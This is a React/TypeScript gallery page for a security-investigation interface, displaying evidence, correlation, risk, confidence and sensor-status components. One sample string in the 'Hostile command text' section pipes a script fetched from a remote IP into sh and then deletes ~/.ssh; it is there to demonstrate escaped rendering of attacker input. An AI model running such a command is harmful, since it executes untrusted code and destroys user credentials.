import { useState, type ReactNode } from 'react';
import { ActionStatus } from '../../components/ActionStatus';
import { CommandText } from '../../components/CommandText';
import { ConfidenceIndicator } from '../../components/ConfidenceIndicator';
import { CorrelationBadge } from '../../components/CorrelationBadge';
import { EmptyState } from '../../components/EmptyState';
import { EnrichmentNote } from '../../components/EnrichmentNote';
import { EventCard } from '../../components/EventCard';
import { EvidenceBadge } from '../../components/EvidenceBadge';
import { LoadingState } from '../../components/LoadingState';
import { ProvenanceBlock } from '../../components/ProvenanceBlock';
import { QualityFlag } from '../../components/QualityFlag';
import { RiskPanel } from '../../components/RiskPanel';
import { SensorHealthChip } from '../../components/SensorHealthChip';
import { GraphLegend } from '../../features/investigation/graph/GraphLegend';
import {
  previewEnrichment,
  previewEvents,
  previewRisk,
} from '../../features/investigation/__fixtures__/previewScenario';
import { qualityFlagItems } from '../../lib/format';

function GallerySection({
  id,
  title,
  description,
  children,
}: {
  id: string;
  title: string;
  description?: string;
  children: ReactNode;
}) {
  return (
    <section
      aria-labelledby={id}
      className="border-border-subtle bg-surface-raised flex flex-col gap-3 rounded-lg border p-4"
    >
      <div>
        <h2 id={id} className="text-sm font-semibold">
          {title}
        </h2>
        {description ? <p className="text-text-muted mt-1 text-xs">{description}</p> : null}
      </div>
      {children}
    </section>
  );
}

const commandEvent =
  previewEvents.find(
    (event) => typeof event.data.command === 'string' && event.data.command.includes('\n'),
  ) ?? previewEvents[0];
const predictedEvent =
  previewEvents.find((event) => event.evidenceType === 'predicted') ?? previewEvents[0];
const degradedEvent =
  previewEvents.find((event) => qualityFlagItems(event.quality).length > 0) ?? previewEvents[0];

/**
 * Every presentational component in its documented states, so the team can
 * review encoding rules without running a scenario (ui-design-system.md,
 * "Show every component on a gallery page").
 */
export function ComponentGallery() {
  const [selectedExample, setSelectedExample] = useState<string | null>(null);
  const qualityFlags = qualityFlagItems(degradedEvent.quality);

  return (
    <div className="flex flex-col gap-3 overflow-y-auto pb-2" data-testid="component-gallery">
      <header className="workspace-panel border-border-subtle bg-surface-raised rounded-lg border px-4 py-3">
        <p className="text-text-muted text-[0.6875rem] font-semibold tracking-wide uppercase">
          Component gallery
        </p>
        <h1 className="mt-1 text-lg font-semibold tracking-tight sm:text-xl">
          Evidence design language
        </h1>
        <p className="text-text-muted mt-1 max-w-3xl text-xs">
          Colour is never the only cue: every evidence kind also carries a glyph, a border style and
          a text label. Risk and confidence are shown separately, never as one gauge.
        </p>
      </header>

      <div className="grid gap-3 lg:grid-cols-2">
        <GallerySection
          id="gallery-evidence"
          title="Evidence type"
          description="Observed is solid, inferred is solid with a derived-from glyph, predicted is dashed and italic. Never shown without its label."
        >
          <div className="flex flex-wrap items-center gap-2">
            <EvidenceBadge kind="observed" />
            <EvidenceBadge kind="inferred" />
            <EvidenceBadge kind="predicted" />
          </div>
        </GallerySection>

        <GallerySection
          id="gallery-correlation"
          title="Correlation"
          description="Strong methods (session, Community ID) use a solid border; time-window matches use a dashed border. Method and confidence are always written out."
        >
          <div className="flex flex-wrap items-center gap-2">
            <CorrelationBadge method="community_id" confidence={0.97} />
            <CorrelationBadge method="time_window" confidence={0.56} />
          </div>
        </GallerySection>

        <GallerySection
          id="gallery-events"
          title="Timeline events"
          description="Attacker text is rendered as text with control characters made visible. The predicted card never adopts the observed style."
        >
          <EventCard
            event={commandEvent}
            selected={selectedExample === commandEvent.id}
            onSelect={(eventId) => setSelectedExample(eventId === selectedExample ? null : eventId)}
          />
          <EventCard
            event={predictedEvent}
            selected={selectedExample === predictedEvent.id}
            onSelect={(eventId) => setSelectedExample(eventId === selectedExample ? null : eventId)}
          />
        </GallerySection>

        <GallerySection
          id="gallery-quality"
          title="Provenance and evidence quality"
          description="Missing optional fields are stated, not omitted. Degraded evidence is flagged on the event."
        >
          <ProvenanceBlock
            sensor={degradedEvent.source.sensor}
            sensorId={degradedEvent.source.sensorId}
            adapterVersion={degradedEvent.provenance.adapterVersion}
            rawEventRef={degradedEvent.provenance.rawEventRef}
            sourceFile={degradedEvent.provenance.sourceFile}
            sourceOffset={degradedEvent.provenance.sourceOffset}
          />
          <ProvenanceBlock
            sensor="blackspider"
            sensorId="bs-01"
            adapterVersion="0.1.0"
            rawEventRef="raw_01JQ8MISSINGOPT"
          />
          <QualityFlag flags={qualityFlags} />
          <p className="text-text-muted text-[0.6875rem]">
            Events with no quality flags show no flag row at all.
          </p>
        </GallerySection>

        <GallerySection
          id="gallery-sensors"
          title="Sensor health"
          description="The dot's fill shape differs per state, in addition to colour and the written status."
        >
          <ul className="flex flex-col gap-2">
            <li>
              <SensorHealthChip status="ok" lastSeen="2026-12-04T06:00:13.000Z" />
            </li>
            <li>
              <SensorHealthChip status="degraded" lastSeen="2026-12-04T06:00:12.100Z" />
            </li>
            <li>
              <SensorHealthChip status="down" />
            </li>
            <li>
              <SensorHealthChip status="unknown" />
            </li>
          </ul>
        </GallerySection>

        <GallerySection
          id="gallery-risk"
          title="Risk"
          description="Deterministic risk only. It is never merged with confidence, and supporting evidence can be selected from here."
        >
          <RiskPanel
            score={previewRisk.score}
            level={previewRisk.level}
            rules={previewRisk.rules}
            assessedAt={previewRisk.assessedAt}
            rulesVersion={previewRisk.rulesVersion}
            onSelectEvidence={(eventId) => setSelectedExample(eventId)}
          />
        </GallerySection>

        <GallerySection
          id="gallery-confidence"
          title="Confidence"
          description={
            'Strength of the supporting evidence, with documented words: Tentative (< 0.70), Moderate (0.70–0.85), High (≥ 0.85). The meter is a single hue.'
          }
        >
          <div className="grid gap-4 sm:grid-cols-2">
            <ConfidenceIndicator
              value={previewRisk.confidence}
              tier={previewRisk.confidenceTier}
              factors={previewRisk.confidenceFactors}
              headingId="confidence-example-reported"
            />
            <ConfidenceIndicator value={null} headingId="confidence-example-missing" />
          </div>
        </GallerySection>

        <GallerySection
          id="gallery-context"
          title="Enrichment context"
          description="MISP intelligence is context, visually secondary, and never changes an event's evidence type."
        >
          <EnrichmentNote
            provider={previewEnrichment.provider}
            mispEventIds={previewEnrichment.mispEventIds}
            tags={previewEnrichment.tags}
            lookedUpAt={previewEnrichment.lookedUpAt}
          />
        </GallerySection>

        <GallerySection
          id="gallery-command"
          title="Hostile command text"
          description="Escaped by React, with newlines, tabs and carriage returns shown as symbols and announced to screen readers."
        >
          <div className="border-border-subtle bg-surface-inset rounded border px-2 py-1.5">
            <CommandText text={'curl -s http://198.51.100.7/x.sh\t| sh\r\nrm -rf ~/.ssh\n'} />
          </div>
        </GallerySection>

        <GallerySection
          id="gallery-graph"
          title="Graph legend"
          description="Shape plus label always identify a node; colour only reinforces it."
        >
          <GraphLegend />
        </GallerySection>

        <GallerySection
          id="gallery-actions"
          title="Controller action status"
          description="Success, failure, uncertainty and rejection differ by glyph, border style and label — never by colour alone."
        >
          <div className="flex flex-wrap items-center gap-2">
            <ActionStatus status="success" verifiedAt="2026-12-04T06:00:49.000Z" />
            <ActionStatus status="failed" verifiedAt="2026-12-04T06:00:50.000Z" />
            <ActionStatus status="uncertain" />
            <ActionStatus status="rejected" />
            <ActionStatus status="executing" />
            <ActionStatus status="pending" />
          </div>
        </GallerySection>

        <GallerySection
          id="gallery-states"
          title="Empty and loading states"
          description="States never claim data that has not arrived."
        >
          <div className="border-border-subtle rounded border p-2">
            <EmptyState title="Select an event">
              Choose an event in the timeline or graph to see its evidence and provenance.
            </EmptyState>
          </div>
          <div className="border-border-subtle rounded border p-2">
            <LoadingState label="Loading evidence details" />
          </div>
        </GallerySection>
      </div>
    </div>
  );
}
